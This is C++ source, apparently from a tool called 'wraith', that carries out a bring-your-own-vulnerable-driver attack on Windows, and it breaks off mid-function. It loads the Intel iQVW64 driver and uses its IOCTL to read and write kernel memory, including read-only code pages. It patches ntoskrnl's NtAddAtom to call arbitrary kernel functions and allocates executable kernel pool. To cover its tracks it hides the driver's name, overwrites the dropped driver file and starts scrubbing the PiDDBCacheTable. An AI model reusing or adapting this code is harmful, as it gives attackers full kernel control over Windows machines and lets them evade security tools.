#include "byovd.h"

#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif
#include <windows.h>
#include <winternl.h>

#include <algorithm>
#include <cctype>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <string>
#include <vector>

#include "../shared/wraith_logic.h"
#include "paths.h"

namespace wraith {
namespace byovd {

namespace {

const wchar_t kDevicePath[] = L"\\\\.\\Nal";
const wchar_t kServicesKey[] = L"SYSTEM\\CurrentControlSet\\Services\\";
constexpr DWORD kIoctlIqvw64 = 0x80862007;
constexpr uint32_t kTagEtwB = 0x42777445; /* "EtwB" */
constexpr uint32_t kStatusSuccess = 0;
constexpr uint32_t kStatusInfoLengthMismatch = 0xC0000004u;
constexpr uint32_t kStatusBufferTooSmall = 0xC0000023u;
constexpr ULONG kSystemModuleInformation = 11;
constexpr ULONG kSystemExtendedHandleInformation = 64;

using NtLoadDriverFn = NTSTATUS(NTAPI *)(PUNICODE_STRING);
using NtUnloadDriverFn = NTSTATUS(NTAPI *)(PUNICODE_STRING);
using RtlInitUnicodeStringFn = void(NTAPI *)(PUNICODE_STRING, PCWSTR);
using RtlAdjustPrivilegeFn = NTSTATUS(NTAPI *)(ULONG, BOOLEAN, BOOLEAN, PBOOLEAN);
using NtQuerySystemInformationFn = NTSTATUS(NTAPI *)(ULONG, PVOID, ULONG, PULONG);

struct Ntdll {
    HMODULE module = GetModuleHandleW(L"ntdll.dll");
    NtLoadDriverFn nt_load_driver = nullptr;
    NtUnloadDriverFn nt_unload_driver = nullptr;
    RtlInitUnicodeStringFn rtl_init_unicode = nullptr;
    RtlAdjustPrivilegeFn rtl_adjust_privilege = nullptr;
    NtQuerySystemInformationFn nt_query_system_information = nullptr;

    Ntdll()
    {
        if (!module) return;
        nt_load_driver = reinterpret_cast<NtLoadDriverFn>(GetProcAddress(module, "NtLoadDriver"));
        nt_unload_driver = reinterpret_cast<NtUnloadDriverFn>(GetProcAddress(module, "NtUnloadDriver"));
        rtl_init_unicode = reinterpret_cast<RtlInitUnicodeStringFn>(GetProcAddress(module, "RtlInitUnicodeString"));
        rtl_adjust_privilege =
            reinterpret_cast<RtlAdjustPrivilegeFn>(GetProcAddress(module, "RtlAdjustPrivilege"));
        nt_query_system_information = reinterpret_cast<NtQuerySystemInformationFn>(
            GetProcAddress(module, "NtQuerySystemInformation"));
    }
};

uint16_t rd16(const uint8_t *p) { uint16_t v; std::memcpy(&v, p, 2); return v; }
uint32_t rd32(const uint8_t *p) { uint32_t v; std::memcpy(&v, p, 4); return v; }
uint64_t rd64(const uint8_t *p) { uint64_t v; std::memcpy(&v, p, 8); return v; }

std::string hexLower(const uint8_t *data, size_t len)
{
    static const char kHex[] = "0123456789abcdef";
    std::string out;
    out.reserve(len * 2);
    for (size_t i = 0; i < len; i++) {
        out.push_back(kHex[(data[i] >> 4) & 0xF]);
        out.push_back(kHex[data[i] & 0xF]);
    }
    return out;
}

std::wstring randomDriverName()
{
    uint8_t r[4];
    wraith_random_bytes(r, sizeof(r));
    return L"WraithSp" + paths::widen(hexLower(r, sizeof(r)));
}

std::wstring tempDirectory()
{
    wchar_t buf[MAX_PATH * 2];
    DWORD n = GetTempPathW((DWORD)(sizeof(buf) / sizeof(buf[0])), buf);
    std::wstring dir = n > 0 ? std::wstring(buf, n) : std::wstring(L".");
    if (!dir.empty() && dir.back() != L'\\') dir.push_back(L'\\');
    return dir;
}

bool writeAll(const std::wstring &path, const std::vector<uint8_t> &data)
{
    HANDLE h = CreateFileW(path.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return false;
    DWORD written = 0;
    bool ok = WriteFile(h, data.data(), (DWORD)data.size(), &written, nullptr) && written == data.size();
    CloseHandle(h);
    return ok;
}

bool regSetString(HKEY root, const std::wstring &keyPath, const wchar_t *name, const std::wstring &value)
{
    HKEY key = nullptr;
    if (RegCreateKeyExW(root, keyPath.c_str(), 0, nullptr, 0, KEY_SET_VALUE, nullptr, &key, nullptr) !=
        ERROR_SUCCESS) {
        return false;
    }
    LONG rc = RegSetValueExW(key, name, 0, REG_SZ, (const BYTE *)value.c_str(),
                             (DWORD)((value.size() + 1) * sizeof(wchar_t)));
    RegCloseKey(key);
    return rc == ERROR_SUCCESS;
}

bool regSetDword(HKEY root, const std::wstring &keyPath, const wchar_t *name, DWORD value)
{
    HKEY key = nullptr;
    if (RegCreateKeyExW(root, keyPath.c_str(), 0, nullptr, 0, KEY_SET_VALUE, nullptr, &key, nullptr) !=
        ERROR_SUCCESS) {
        return false;
    }
    LONG rc = RegSetValueExW(key, name, 0, REG_DWORD, (const BYTE *)&value, sizeof(value));
    RegCloseKey(key);
    return rc == ERROR_SUCCESS;
}

bool iequalsAscii(const char *a, const char *b)
{
    if (!a || !b) return false;
    while (*a && *b) {
        unsigned char ca = (unsigned char)*a++, cb = (unsigned char)*b++;
        if (std::tolower(ca) != std::tolower(cb)) return false;
    }
    return *a == 0 && *b == 0;
}

bool isBufferStatus(NTSTATUS status)
{
    uint32_t value = (uint32_t)status;
    return value == kStatusInfoLengthMismatch || value == kStatusBufferTooSmall;
}

std::string statusHex(NTSTATUS status)
{
    char buf[16];
    std::snprintf(buf, sizeof(buf), "0x%08lx", (unsigned long)(uint32_t)status);
    return buf;
}

bool enableLoadDriverPrivilege(const Ntdll &nt)
{
    LUID luid{};
    if (!nt.rtl_adjust_privilege || !LookupPrivilegeValueW(nullptr, L"SeLoadDriverPrivilege", &luid)) {
        return false;
    }
    BOOLEAN old = FALSE;
    return nt.rtl_adjust_privilege((ULONG)luid.LowPart, TRUE, FALSE, &old) == 0;
}

/* Windows 11 24H2+ zeroes every module ImageBase returned by
   SystemModuleInformation (and EnumDeviceDrivers) unless SeDebugPrivilege is
   enabled in the calling token; an elevated token holds it disabled by
   default. */
bool enableDebugPrivilege(const Ntdll &nt)
{
    HANDLE token = nullptr;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &token)) {
        LUID luid{};
        if (LookupPrivilegeValueW(nullptr, L"SeDebugPrivilege", &luid)) {
            TOKEN_PRIVILEGES tp{};
            tp.PrivilegeCount = 1;
            tp.Privileges[0].Luid = luid;
            tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
            SetLastError(ERROR_SUCCESS);
            BOOL adjusted = AdjustTokenPrivileges(token, FALSE, &tp, sizeof(tp), nullptr, nullptr);
            DWORD err = GetLastError();
            CloseHandle(token);
            if (adjusted && err == ERROR_SUCCESS) return true;
        } else {
            CloseHandle(token);
        }
    }
    if (nt.rtl_adjust_privilege) {
        BOOLEAN old = FALSE;
        if (nt.rtl_adjust_privilege(20 /* SeDebugPrivilege */, TRUE, FALSE, &old) == 0) return true;
    }
    return false;
}

bool loadKernelService(const Ntdll &nt, const std::wstring &serviceName, const std::wstring &imagePath)
{
    if (!nt.nt_load_driver || !nt.rtl_init_unicode) return false;
    enableLoadDriverPrivilege(nt);
    std::wstring serviceKey = std::wstring(kServicesKey) + serviceName;
    if (!regSetString(HKEY_LOCAL_MACHINE, serviceKey, L"ImagePath", L"\\??\\" + imagePath)) return false;
    regSetDword(HKEY_LOCAL_MACHINE, serviceKey, L"Type", 1 /* SERVICE_KERNEL_DRIVER */);
    std::wstring regPath = L"\\Registry\\Machine\\System\\CurrentControlSet\\Services\\" + serviceName;
    UNICODE_STRING us{};
    nt.rtl_init_unicode(&us, regPath.c_str());
    return nt.nt_load_driver(&us) == 0;
}

bool unloadKernelService(const Ntdll &nt, const std::wstring &serviceName, const std::wstring &imagePath)
{
    bool ok = false;
    if (nt.nt_unload_driver && nt.rtl_init_unicode) {
        std::wstring regPath = L"\\Registry\\Machine\\System\\CurrentControlSet\\Services\\" + serviceName;
        UNICODE_STRING us{};
        nt.rtl_init_unicode(&us, regPath.c_str());
        ok = nt.nt_unload_driver(&us) == 0;
    }
    RegDeleteTreeW(HKEY_LOCAL_MACHINE, (std::wstring(kServicesKey) + serviceName).c_str());

    /* Overwrite the dropped driver file with random bytes, then delete it. */
    DWORD attributes = GetFileAttributesW(imagePath.c_str());
    if (attributes != INVALID_FILE_ATTRIBUTES) {
        LARGE_INTEGER size{};
        HANDLE h = CreateFileW(imagePath.c_str(), GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, 0, nullptr);
        if (h != INVALID_HANDLE_VALUE) {
            GetFileSizeEx(h, &size);
            if (size.QuadPart > 0 && size.QuadPart < 16 * 1024 * 1024) {
                std::vector<uint8_t> noise((size_t)size.QuadPart);
                wraith_random_bytes(noise.data(), noise.size());
                DWORD written = 0;
                WriteFile(h, noise.data(), (DWORD)noise.size(), &written, nullptr);
            }
            CloseHandle(h);
        }
        SetFileAttributesW(imagePath.c_str(), FILE_ATTRIBUTE_NORMAL);
        DeleteFileW(imagePath.c_str());
    }
    return ok;
}

/* ------------------------------------------------------------------------- */
/* iQVW64 IOCTL 0x80862007: kernel memcpy / physical map (METHOD_NEITHER).   */
/*   0x25 get physical address   in +0x18 VA        out +0x10 physical        */
/*   0x19 map physical I/O space in +0x20 phys, +0x28 size   out +0x10 status, +0x18 VA */
/*   0x1a unmap I/O space        in +0x18 VA, +0x28 size                      */
/*   0x33 kernel memcpy          in +0x10 src, +0x18 dst, +0x20 size          */
/* ------------------------------------------------------------------------- */
class Iqvw64 {
public:
    explicit Iqvw64(HANDLE device) : device_(device) {}
    bool valid() const { return device_ != INVALID_HANDLE_VALUE && device_ != nullptr; }

    bool kernelRead(uint64_t kernelSrc, void *userDst, size_t size) const
    {
        return copy((uint64_t)(uintptr_t)userDst, kernelSrc, size);
    }
    bool kernelWrite(uint64_t kernelDst, const void *userSrc, size_t size) const
    {
        return copy(kernelDst, (uint64_t)(uintptr_t)userSrc, size);
    }

    /* Write to kernel memory that may be read-only (code pages) by mapping the
       target physical pages with MmMapIoSpace, copying, then unmapping. */
    bool kernelWriteProtected(uint64_t kernelDst, const void *userSrc, size_t size) const
    {
        const uint8_t *src = static_cast<const uint8_t *>(userSrc);
        while (size > 0) {
            size_t pageLeft = 0x1000 - (size_t)(kernelDst & 0xFFF);
            size_t chunk = std::min(size, pageLeft);
            uint64_t phys = physicalAddress(kernelDst);
            if (!phys) return false;
            uint32_t status = 0;
            uint64_t mapped = mapIoSpace(phys, (uint32_t)chunk, &status);
            if (!mapped || status != kStatusSuccess) return false;
            bool ok = copy(mapped, (uint64_t)(uintptr_t)src, chunk);
            unmapIoSpace(mapped, (uint32_t)chunk);
            if (!ok) return false;
            src += chunk;
            kernelDst += chunk;
            size -= chunk;
        }
        return true;
    }

    uint64_t physicalAddress(uint64_t va) const
    {
        Request req{};
        req.cmd = 0x25;
        req.f18 = va;
        if (!ioctl(req, 0x20)) return 0;
        return req.f10;
    }

    uint64_t mapIoSpace(uint64_t phys, uint32_t size, uint32_t *status) const
    {
        Request req{};
        req.cmd = 0x19;
        req.f20 = phys;
        req.f28 = size;
        if (!ioctl(req, 0x30)) {
            if (status) *status = 0xC0000001;
            return 0;
        }
        if (status) *status = (uint32_t)req.f10;
        return req.f18;
    }

    bool unmapIoSpace(uint64_t va, uint32_t size) const
    {
        Request req{};
        req.cmd = 0x1a;
        req.f18 = va;
        req.f28 = size;
        return ioctl(req, 0x30);
    }

private:
    struct Request {
        uint64_t cmd, f08, f10, f18, f20, f28;
    };

    bool ioctl(Request &req, DWORD inSize) const
    {
        DWORD returned = 0;
        return DeviceIoControl(device_, kIoctlIqvw64, &req, inSize, nullptr, 0, &returned, nullptr) != 0;
    }

    bool copy(uint64_t dst, uint64_t src, size_t size) const
    {
        Request req{};
        req.cmd = 0x33;
        req.f10 = src;
        req.f18 = dst;
        req.f20 = (uint64_t)size;
        return ioctl(req, 0x28);
    }

    HANDLE device_;
};

/* ------------------------------------------------------------------------- */
/* Kernel module / export resolution through the iQVW64 read primitive.      */
/* ------------------------------------------------------------------------- */
struct KernelApi {
    const Iqvw64 &io;
    uint64_t ntoskrnl = 0;
    mutable uint64_t ntAddAtom = 0;
    mutable std::string lookupNote;

    explicit KernelApi(const Iqvw64 &i) : io(i) {}

    uint64_t findModule(const std::string &moduleName) const
    {
        lookupNote.clear();
        uint64_t base = findModuleInList(moduleName);
        if (base) return base;
        std::string listNote = lookupNote;
        base = findModuleByEnumDeviceDrivers(moduleName);
        if (base) {
            lookupNote.clear();
            return base;
        }
        if (!listNote.empty() && !lookupNote.empty()) lookupNote = listNote + "; " + lookupNote;
        else if (lookupNote.empty()) lookupNote = listNote;
        return 0;
    }

    uint64_t findModuleInList(const std::string &moduleName) const
    {
        Ntdll nt;
        auto query = nt.nt_query_system_information;
        if (!query) {
            lookupNote = "NtQuerySystemInformation is unavailable";
            return 0;
        }
        ULONG size = 0;
        NTSTATUS st = query(kSystemModuleInformation, nullptr, 0, &size);
        if (st != (NTSTATUS)kStatusSuccess && !isBufferStatus(st)) {
            lookupNote = "module list query failed (" + statusHex(st) + ")";
            return 0;
        }
        ULONG capacity = size;
        if (capacity < 8 + WRAITH_MODULE_ENTRY_SIZE) capacity = 0x40000;
        for (int attempt = 0; attempt < 8; ++attempt) {
            void *buffer = VirtualAlloc(nullptr, capacity, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
            if (!buffer) {
                lookupNote = "module list allocation failed";
                return 0;
            }
            ULONG returned = capacity;
            st = query(kSystemModuleInformation, buffer, capacity, &returned);
            if (isBufferStatus(st)) {
                VirtualFree(buffer, 0, MEM_RELEASE);
                ULONG next = returned > capacity ? returned : capacity * 2;
                if (next <= capacity || next > 0x8000000u) {
                    lookupNote = "module list query kept resizing";
                    return 0;
                }
                capacity = next;
                continue;
            }
            if (st < 0) {
                VirtualFree(buffer, 0, MEM_RELEASE);
                lookupNote = "module list query failed (" + statusHex(st) + ")";
                return 0;
            }
            const uint8_t *base = static_cast<const uint8_t *>(buffer);
            uint32_t count = rd32(base);
            int zeroBase = 0;
            uint64_t result = wraith_find_module_base(base, capacity, moduleName.c_str(), &zeroBase);
            VirtualFree(buffer, 0, MEM_RELEASE);
            if (!result && zeroBase) {
                lookupNote = std::to_string(count) +
                             " modules listed but their ImageBase is zero (SeDebugPrivilege not enabled)";
            } else if (!result) {
                lookupNote = "not in the " + std::to_string(count) + " module system list";
            }
            return result;
        }
        lookupNote = "module list query kept resizing";
        return 0;
    }

    uint64_t findModuleByEnumDeviceDrivers(const std::string &moduleName) const
    {
        using EnumDriversFn = BOOL(WINAPI *)(LPVOID *, DWORD, LPDWORD);
        using DriverBaseNameFn = DWORD(WINAPI *)(LPVOID, LPWSTR, DWORD);
        HMODULE source = GetModuleHandleW(L"kernel32.dll");
        EnumDriversFn enumerate =
            source ? reinterpret_cast<EnumDriversFn>(GetProcAddress(source, "K32EnumDeviceDrivers")) : nullptr;
        DriverBaseNameFn baseName = source ? reinterpret_cast<DriverBaseNameFn>(
                                                 GetProcAddress(source, "K32GetDeviceDriverBaseNameW"))
                                           : nullptr;
        HMODULE psapi = nullptr;
        if (!enumerate || !baseName) {
            psapi = LoadLibraryW(L"psapi.dll");
            if (psapi) {
                if (!enumerate) {
                    enumerate = reinterpret_cast<EnumDriversFn>(GetProcAddress(psapi, "EnumDeviceDrivers"));
                }
                if (!baseName) {
                    baseName = reinterpret_cast<DriverBaseNameFn>(GetProcAddress(psapi, "GetDeviceDriverBaseNameW"));
                }
            }
        }
        if (!enumerate || !baseName) {
            if (psapi) FreeLibrary(psapi);
            lookupNote = "EnumDeviceDrivers is unavailable";
            return 0;
        }
        DWORD needed = 0;
        enumerate(nullptr, 0, &needed);
        uint64_t result = 0;
        if (needed >= sizeof(void *)) {
            std::vector<void *> drivers(needed / sizeof(void *));
            if (enumerate(drivers.data(), (DWORD)(drivers.size() * sizeof(void *)), &needed)) {
                for (void *entry : drivers) {
                    if (!entry) continue;
                    wchar_t name[260] = {};
                    if (!baseName(entry, name, 260)) continue;
                    std::string narrow = paths::narrow(name);
                    if (wraith_module_name_matches(narrow.c_str(), narrow.size(), moduleName.c_str())) {
                        result = (uint64_t)(uintptr_t)entry;
                        break;
                    }
                }
                if (!result) {
                    bool sawZero = false;
                    for (void *entry : drivers) {
                        if (!entry) {
                            sawZero = true;
                            break;
                        }
                    }
                    lookupNote = sawZero ? "EnumDeviceDrivers returned zero bases"
                                         : "not in the EnumDeviceDrivers list";
                }
            } else {
                lookupNote = "EnumDeviceDrivers failed";
            }
        } else {
            lookupNote = "EnumDeviceDrivers returned no drivers";
        }
        if (psapi) FreeLibrary(psapi);
        return result;
    }

    bool moduleBounds(uint64_t moduleBase, uint64_t *end) const
    {
        uint8_t headers[0x800];
        if (!moduleBase || !end || !io.kernelRead(moduleBase, headers, sizeof(headers))) return false;
        if (rd16(headers) != 0x5A4D) return false;
        uint32_t peOff = rd32(headers + 0x3C);
        if ((uint64_t)peOff + 0x54 > sizeof(headers) || rd32(headers + peOff) != 0x00004550) return false;
        uint32_t sizeOfImage = rd32(headers + peOff + 0x50);
        if (sizeOfImage < 0x1000 || sizeOfImage > 0x8000000) return false;
        *end = moduleBase + sizeOfImage;
        return true;
    }

    uint64_t resolveExport(uint64_t moduleBase, const char *name) const
    {
        if (!moduleBase || !name) return 0;
        uint8_t dos[0x40];
        if (!io.kernelRead(moduleBase, dos, sizeof(dos))) return 0;
        if (rd16(dos) != 0x5A4D) return 0;
        uint32_t peOff = rd32(dos + 0x3C);
        uint8_t nt[0x108];
        if (!io.kernelRead(moduleBase + peOff, nt, sizeof(nt))) return 0;
        if (rd32(nt) != 0x00004550) return 0;
        if (rd16(nt + 0x18) != 0x20B) return 0;
        uint32_t exportRva = rd32(nt + 0x88);
        uint32_t exportSize = rd32(nt + 0x8C);
        if (!exportRva || !exportSize || exportSize > 0x2000000) return 0;

        std::vector<uint8_t> dir(exportSize);
        if (!io.kernelRead(moduleBase + exportRva, dir.data(), dir.size())) return 0;
        const uint8_t *ed = dir.data();
        uint32_t numberOfFunctions = rd32(ed + 0x14);
        uint32_t numberOfNames = rd32(ed + 0x18);
        uint32_t addrFunctions = rd32(ed + 0x1C);
        uint32_t addrNames = rd32(ed + 0x20);
        uint32_t addrOrdinals = rd32(ed + 0x24);

        auto localPtr = [&](uint32_t rva, size_t need) -> const uint8_t * {
            if (rva < exportRva) return nullptr;
            uint64_t off = (uint64_t)rva - exportRva;
            if (off + need > exportSize) return nullptr;
            return ed + off;
        };

        for (uint32_t i = 0; i < numberOfNames; i++) {
            const uint8_t *np = localPtr(addrNames + i * 4, 4);
            if (!np) return 0;
            uint32_t nameRva = rd32(np);
            uint64_t maxLen = (uint64_t)exportRva + exportSize - nameRva;
            if (nameRva < exportRva || maxLen == 0) continue;
            const uint8_t *str = localPtr(nameRva, 1);
            if (!str) continue;
            std::string exportName;
            for (size_t j = 0; j < maxLen && str[j]; ++j) exportName.push_back((char)str[j]);
            if (!iequalsAscii(exportName.c_str(), name)) continue;

            const uint8_t *op = localPtr(addrOrdinals + i * 2, 2);
            if (!op) return 0;
            uint16_t ord = rd16(op);
            if (ord >= numberOfFunctions) return 0;
            const uint8_t *fp = localPtr(addrFunctions + ord * 4, 4);
            if (!fp) return 0;
            uint32_t funcRva = rd32(fp);
            if (funcRva <= 0x1000) return 0;
            if (funcRva >= exportRva && funcRva < exportRva + exportSize) return 0; /* forwarded */
            return moduleBase + funcRva;
        }
        return 0;
    }

    uint64_t kernelNtAddAtom() const
    {
        if (!ntAddAtom && ntoskrnl) ntAddAtom = resolveExport(ntoskrnl, "NtAddAtom");
        return ntAddAtom;
    }

    /* Calls an arbitrary kernel function (up to 3 args) by temporarily
       replacing ntoskrnl!NtAddAtom with `mov rax, fn; jmp rax` and invoking
       the user-mode NtAddAtom syscall stub. Always restores the original. */
    bool callKernel(uint64_t fn, uint64_t a1, uint64_t a2, uint64_t a3, uint64_t *result) const
    {
        if (result) *result = 0;
        uint64_t ntadd = kernelNtAddAtom();
        if (!fn || !ntadd) return false;
        uint8_t original[12];
        if (!io.kernelRead(ntadd, original, sizeof(original))) return false;
        uint8_t stub[12] = {0x48, 0xB8, 0, 0, 0, 0, 0, 0, 0, 0, 0xFF, 0xE0};
        std::memcpy(stub + 2, &fn, 8);
        bool patched = std::memcmp(original, stub, sizeof(stub)) != 0;
        if (patched && !io.kernelWriteProtected(ntadd, stub, sizeof(stub))) return false;

        HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
        auto userNtAddAtom =
            ntdll ? reinterpret_cast<uint64_t (*)(uint64_t, uint64_t, uint64_t)>(GetProcAddress(ntdll, "NtAddAtom"))
                  : nullptr;
        if (userNtAddAtom) {
            uint64_t ret = userNtAddAtom(a1, a2, a3);
            if (result) *result = ret;
        }
        bool restoreOk = true;
        if (patched) restoreOk = io.kernelWriteProtected(ntadd, original, sizeof(original));
        return userNtAddAtom != nullptr && restoreOk;
    }

    uint64_t allocPool(size_t size, uint32_t tag) const
    {
        uint64_t fn = resolveExport(ntoskrnl, "ExAllocatePoolWithTag");
        if (!fn) return 0;
        uint64_t result = 0;
        if (!callKernel(fn, 0 /* NonPagedPool, executable */, size, tag, &result)) return 0;
        return result;
    }

    bool freePool(uint64_t pointer) const
    {
        if (!pointer) return true;
        uint64_t fn = resolveExport(ntoskrnl, "ExFreePool");
        if (!fn) return false;
        uint64_t ignored = 0;
        return callKernel(fn, pointer, 0, 0, &ignored);
    }

    /* PE section of a live kernel module through kernel reads. */
    bool readSection(uint64_t moduleBase, const char *sectionName, std::vector<uint8_t> *out, uint32_t *vaOut) const
    {
        if (!moduleBase || !sectionName || !out) return false;
        uint8_t headers[0x1000];
        if (!io.kernelRead(moduleBase, headers, sizeof(headers))) return false;
        if (rd16(headers) != 0x5A4D) return false;
        uint32_t peOff = rd32(headers + 0x3C);
        if (peOff + 0x18 > sizeof(headers) || rd32(headers + peOff) != 0x00004550) return false;
        uint16_t numSections = rd16(headers + peOff + 6);
        uint16_t optSize = rd16(headers + peOff + 20);
        uint32_t secOff = peOff + 24 + optSize;
        for (uint16_t i = 0; i < numSections; i++) {
            if (secOff + 40 > sizeof(headers)) return false;
            const uint8_t *sec = headers + secOff;
            char name[9] = {};
            std::memcpy(name, sec, 8);
            if (std::strncmp(name, sectionName, 8) == 0) {
                uint32_t vsize = rd32(sec + 8);
                uint32_t va = rd32(sec + 12);
                uint32_t rawSize = rd32(sec + 16);
                uint32_t size = std::max(vsize, rawSize);
                if (size == 0 || size > 0x4000000) return false;
                out->resize(size);
                if (!io.kernelRead(moduleBase + va, out->data(), out->size())) return false;
                if (vaOut) *vaOut = va;
                return true;
            }
            secOff += 40;
        }
        return false;
    }

    bool findPatternInSection(uint64_t moduleBase, const char *sectionName, const uint8_t *expected,
                              const char *mask, uint64_t *addressOut) const
    {
        size_t patternLen = std::strlen(mask);
        if (patternLen == 0 || patternLen > 0x400) return false;
        std::vector<uint8_t> data;
        uint32_t va = 0;
        if (!readSection(moduleBase, sectionName, &data, &va)) return false;
        if (data.size() < patternLen) return false;
        for (size_t off = 0; off + patternLen <= data.size(); ++off) {
            bool match = true;
            for (size_t j = 0; j < patternLen; ++j) {
                if (mask[j] == 'x' && data[off + j] != expected[j]) {
                    match = false;
                    break;
                }
            }
            if (match) {
                *addressOut = moduleBase + va + off;
                return true;
            }
        }
        return false;
    }

    /* Scan the executable sections of a module, like the payload does. */
    bool findPatternExecutable(uint64_t moduleBase, const uint8_t *expected, const char *mask,
                               uint64_t *addressOut) const
    {
        uint8_t headers[0x1000];
        if (!io.kernelRead(moduleBase, headers, sizeof(headers))) return false;
        if (rd16(headers) != 0x5A4D) return false;
        uint32_t peOff = rd32(headers + 0x3C);
        if (peOff + 0x18 > sizeof(headers) || rd32(headers + peOff) != 0x00004550) return false;
        uint16_t numSections = rd16(headers + peOff + 6);
        uint16_t optSize = rd16(headers + peOff + 20);
        uint32_t secOff = peOff + 24 + optSize;
        size_t patternLen = std::strlen(mask);
        for (uint16_t i = 0; i < numSections; i++) {
            if (secOff + 40 > sizeof(headers)) return false;
            const uint8_t *sec = headers + secOff;
            uint32_t characteristics = rd32(sec + 36);
            char name[9] = {};
            std::memcpy(name, sec, 8);
            if ((characteristics & 0x20000000 /* IMAGE_SCN_MEM_EXECUTE */) != 0) {
                std::vector<uint8_t> data;
                uint32_t va = 0;
                if (readSection(moduleBase, name, &data, &va) && data.size() >= patternLen) {
                    for (size_t off = 0; off + patternLen <= data.size(); ++off) {
                        bool match = true;
                        for (size_t j = 0; j < patternLen; ++j) {
                            if (mask[j] == 'x' && data[off + j] != expected[j]) {
                                match = false;
                                break;
                            }
                        }
                        if (match) {
                            *addressOut = moduleBase + va + off;
                            return true;
                        }
                    }
                }
            }
            secOff += 40;
        }
        return false;
    }
};

/* Hide the loaded driver's LDR BaseDllName (SystemExtendedHandleInformation ->
   FILE_OBJECT -> DeviceObject -> DriverObject -> DriverSection). */
bool hideDriverName(const KernelApi &k, HANDLE device)
{
    Ntdll nt;
    auto query = nt.nt_query_system_information;
    if (!query) return false;
    ULONG size = 0;
    NTSTATUS st = query(kSystemExtendedHandleInformation, nullptr, 0, &size);
    for (int attempt = 0; attempt < 8; ++attempt) {
        if (!isBufferStatus(st) || size == 0) return false;
        void *buffer = VirtualAlloc(nullptr, size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!buffer) return false;
        st = query(kSystemExtendedHandleInformation, buffer, size, &size);
        if (isBufferStatus(st)) {
            VirtualFree(buffer, 0, MEM_RELEASE);
            continue;
        }
        if (st < 0) {
            VirtualFree(buffer, 0, MEM_RELEASE);
            return false;
        }
        const uint8_t *base = static_cast<const uint8_t *>(buffer);
        uint64_t count = rd64(base);
        uint64_t object = 0;
        DWORD pid = GetCurrentProcessId();
        uint64_t wantedHandle = (uint64_t)(uintptr_t)device;
        for (uint64_t i = 0; i < count; i++) {
            const uint8_t *entry = base + 0x10 + i * 0x28;
            uint64_t entryProcess = rd64(entry + 8);
            uint64_t entryHandle = rd64(entry + 0x10);
            if (entryProcess == pid && entryHandle == wantedHandle) {
                object = rd64(entry);
                break;
            }
        }
        VirtualFree(buffer, 0, MEM_RELEASE);
        if (!object) return false;

        uint64_t deviceObject = 0;
        if (!k.io.kernelRead(object + 8, &deviceObject, 8) || !deviceObject) return false;
        uint64_t driverObject = 0;
        if (!k.io.kernelRead(deviceObject + 8, &driverObject, 8) || !driverObject) return false;
        uint64_t driverSection = 0;
        if (!k.io.kernelRead(driverObject + 0x28, &driverSection, 8) || !driverSection) return false;
        uint8_t zero[16] = {};
        return k.io.kernelWrite(driverSection + 0x58 /* LDR_DATA_TABLE_ENTRY.BaseDllName */, zero, sizeof(zero));
    }
    return false;
}

ULONG windowsBuildNumber()
{
    static ULONG cached = 0;
    if (cached) return cached;
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    using RtlGetNtVersionNumbersFn = void(NTAPI *)(PDWORD, PDWORD, PDWORD);
    auto fn = ntdll ? reinterpret_cast<RtlGetNtVersionNumbersFn>(GetProcAddress(ntdll, "RtlGetNtVersionNumbers"))
                    : nullptr;
    if (!fn) return 0;
    DWORD major = 0, minor = 0, build = 0;
    fn(&major, &minor, &build);
    cached = build & 0xFFFF;
    return cached;
}

/* Best-effort removal of the temporary service from PiDDBCacheTable. The byte
   patterns are Windows-build specific; if they do not match, or on 24H2+ where
   the kernel code they were taken from changed, the phase simply continues
   (the original does the same). */
void cleanupDriverCacheEntry(const KernelApi &k, const std::vector<uint8_t> &iqvw64, const std::wstring &tempPath)
{
    if (!k.ntoskrnl || iqvw64.size() < 0x40) return;
    if (windowsBuildNumber() >= 26100) return;
    static const char kMask1[] = "xxxxxx????xxxxx????xxx????xxxxx????x????xx?x";
    static const uint8_t kPat1[] = {0x8b, 0xd8, 0x85, 0xc0, 0x0f, 0x88, 0, 0, 0, 0, 0x65, 0x48,
                                    0x8b, 0x04, 0x25, 0, 0, 0, 0, 0x66, 0xff, 0x88, 0, 0, 0, 0,
                                    0xb2, 0x01, 0x48, 0x8d, 0x0d, 0, 0, 0, 0, 0xe8, 0, 0, 0, 0,
                                    0x4c, 0x8b, 0x00, 0x24};
    static const char kMask2[] = "xxxxxx";
    static const uint8_t kPat2[] = {0x66, 0x03, 0xd2, 0x48, 0x8d, 0x0d};
    static const char kMask3[] = "xxx????xxxxx????xxx????x????x";
    static const uint8_t kPat3[] = {0x48, 0x8b, 0x0d, 0, 0, 0, 0, 0x48, 0x85, 0xc9, 0x0f,
                                    0x85, 0, 0, 0, 0, 0x48, 0x8d, 0x0d, 0, 0, 0, 0, 0xe8,
                                    0, 0, 0, 0, 0xe8};
    static const char kMask4[] = "xxxxxx????xxxxx????xxx????xxxxx????xx????xx?x";
    static const uint8_t kPat4[] = {0x8b, 0xd8, 0x85, 0xc0, 0x0f, 0x88, 0, 0, 0, 0, 0x65, 0x48,
                                    0x8b, 0x04, 0x25, 0, 0, 0, 0, 0x48, 0x8d, 0x0d, 0, 0, 0, 0,
                                    0xb2, 0x01, 0x66, 0xff, 0x88, 0, 0, 0, 0, 0x90, 0xe8, 0, 0,
                                    0, 0, 0x4c, 0x8b, 0x00, 0x24};
    static const char kMask5[] = "xxxxxxxx";
    static const uint8_t kPat5[] = {0x48, 0x8b, 0xf9, 0x33, 0xc0, 0x48, 0x8d, 0x0d};

    auto readDword = [&](uint64_t addr, uint32_t &out) -> bool {
        uint8_t b[4];
        if (!k.io.kernelRead(addr, b, 4)) return false;
        out = rd32(b);
        return true;
    };
    auto followRip = [&](uint64_t insn) -> uint64_t {
        uint32_t disp = 0;
        if (!readDword(insn + 3, disp)) return 0;
        return insn + 7 + (int64_t)(int32_t)disp;
    };

